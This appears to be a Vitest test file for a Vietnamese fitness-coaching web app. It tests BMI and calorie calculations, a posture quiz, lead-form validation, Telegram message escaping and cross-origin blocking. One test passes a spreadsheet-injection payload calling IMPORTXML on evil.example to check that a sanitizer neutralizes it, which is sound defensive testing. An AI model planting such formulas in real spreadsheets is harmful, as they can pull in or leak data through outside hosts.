import { NextRequest } from 'next/server';
import { describe, expect, it } from 'vitest';
import {
  calculateScientificTdee,
  classifyAsianBmi,
  evaluatePostureQuiz,
} from '@/lib/fitness-math';
import { LeadSubmissionSchema, normalizeVietnamesePhone } from '@/lib/validation';
import {
  formatTelegramHtmlMessage,
  sanitizeSpreadsheetFormula,
} from '@/lib/notifications';
import { POST } from '@/app/api/leads/route';

describe('Asian-Pacific BMI & Scientific TDEE Engine', () => {
  it('classifies BMI 23.4 as Asian Overweight Tier 1 instead of Western normal', () => {
    const info = classifyAsianBmi(23.4);
    expect(info.tone).toBe('orange');
    expect(info.category).toContain('23.0 – 24.9');
  });

  it('protects petite female office workers/students from dropping calories below safe BMR floor', () => {
    const res = calculateScientificTdee({
      gender: 'female',
      age: 22,
      heightCm: 152,
      weightKg: 45,
      activityMultiplier: 1.2,
      goal: 'fat-loss',
      audienceMode: 'student',
    });

    expect(res.bmrFloorProtected).toBe(true);
    expect(res.targetCalories).toBeGreaterThanOrEqual(1200);
    expect(res.targetCalories).toBeGreaterThanOrEqual(res.bmr);
    expect(res.disclaimer).toContain('không thay thế chẩn đoán');
  });

  it('calculates macros with daily steps label and recommends valid package', () => {
    const officeRes = calculateScientificTdee({
      gender: 'male',
      age: 30,
      heightCm: 172,
      weightKg: 76,
      activityMultiplier: 1.2,
      stepsLabel: 'Dưới 4.000 bước/ngày',
      goal: 'fat-loss',
      audienceMode: 'office',
    });

    expect(officeRes.bmi).toBe(25.7);
    expect(officeRes.recommendedPackageId).toBe('goi-su-tu');
    expect(officeRes.recommendedSummary).toContain('Dưới 4.000 bước/ngày');
    expect(officeRes.macros.proteinG).toBeGreaterThan(110);
  });

  it('scores posture screening accurately with non-medical disclaimer', () => {
    const low = evaluatePostureQuiz([0, 1, 0, 1, 0], ['Ít tĩnh tại']);
    expect(low.riskLevel).toBe('low');

    const high = evaluatePostureQuiz([3, 3, 2, 2, 2], ['Ngồi lâu', 'Mỏi nhiều vùng']);
    expect(high.riskLevel).toBe('high');
    expect(high.totalScore).toBe(12);
    expect(high.disclaimer).toContain('không thay thế');
  });
});

describe('Security, Formula Sanitization & Lead API Route', () => {
  it('neutralizes spreadsheet formula injection prefixes (=, +, -, @)', () => {
    expect(sanitizeSpreadsheetFormula('=IMPORTXML("https://evil.example","//a")')).toBe(
      '\'=IMPORTXML("https://evil.example","//a")',
    );
    expect(sanitizeSpreadsheetFormula('+84962708054')).toBe("'+84962708054");
    expect(sanitizeSpreadsheetFormula('Ngô Nguyễn Thành Đạt')).toBe('Ngô Nguyễn Thành Đạt');
  });

  it('normalizes +84 phone numbers and enforces mandatory privacy consent', () => {
    expect(normalizeVietnamesePhone('+84 962.708.054')).toBe('0962708054');

    const missingConsent = LeadSubmissionSchema.safeParse({
      fullName: 'Trần Minh Khôi',
      phone: '0912345678',
      segment: 'student',
      selectedPackageId: 'goi-cuu-non',
      consentGiven: false,
    });
    expect(missingConsent.success).toBe(false);

    const valid = LeadSubmissionSchema.safeParse({
      fullName: 'Trần Minh Khôi',
      phone: '+84 912-345-678',
      segment: 'student',
      selectedPackageId: 'goi-su-tu',
      goalNote: 'Muốn giảm < 5kg mỡ bụng & tăng cơ vai',
      consentGiven: true,
    });

    expect(valid.success).toBe(true);
    if (valid.success) {
      const tgMsg = formatTelegramHtmlMessage(valid.data, '01/12/2026 00:05:00');
      expect(tgMsg).toContain('&lt; 5kg mỡ bụng &amp; tăng cơ vai');
      expect(tgMsg).toContain('https://zalo.me/0912345678');
    }
  });

  it('blocks unauthorized cross-origin POST requests with HTTP 403', async () => {
    const req = new NextRequest('https://procoaching-ngonguyenthanhdat.vercel.app/api/leads', {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
        origin: 'https://malicious-site.example',
        host: 'procoaching-ngonguyenthanhdat.vercel.app',
      },
      body: JSON.stringify({
        fullName: 'Test',
        phone: '0912345678',
        segment: 'office',
        consentGiven: true,
      }),
    });

    const res = await POST(req);
    expect(res.status).toBe(403);
  });

  it('reports delivered=false honestly on Vercel when no webhook env vars are configured', async () => {
    const prevVercel = process.env.VERCEL;
    process.env.VERCEL = '1';

    try {
      const req = new NextRequest('https://procoaching-ngonguyenthanhdat.vercel.app/api/leads', {
        method: 'POST',
        headers: {
          'content-type': 'application/json',
          origin: 'https://procoaching-ngonguyenthanhdat.vercel.app',
          host: 'procoaching-ngonguyenthanhdat.vercel.app',
          'x-forwarded-for': '203.0.113.55',
        },
        body: JSON.stringify({
          fullName: 'Nguyễn Văn An',
          phone: '0912345678',
          segment: 'office',
          selectedPackageId: 'goi-cuu-non',
          consentGiven: true,
        }),
      });

      const res = await POST(req);
      const json = await res.json();
      expect(res.status).toBe(200);
      expect(json.ok).toBe(true);
      expect(json.delivered).toBe(false);
      // Không rò rỉ thông tin cấu hình nội bộ
      expect(json.delivery).toBeUndefined();
    } finally {
      process.env.VERCEL = prevVercel;
    }
  });
});
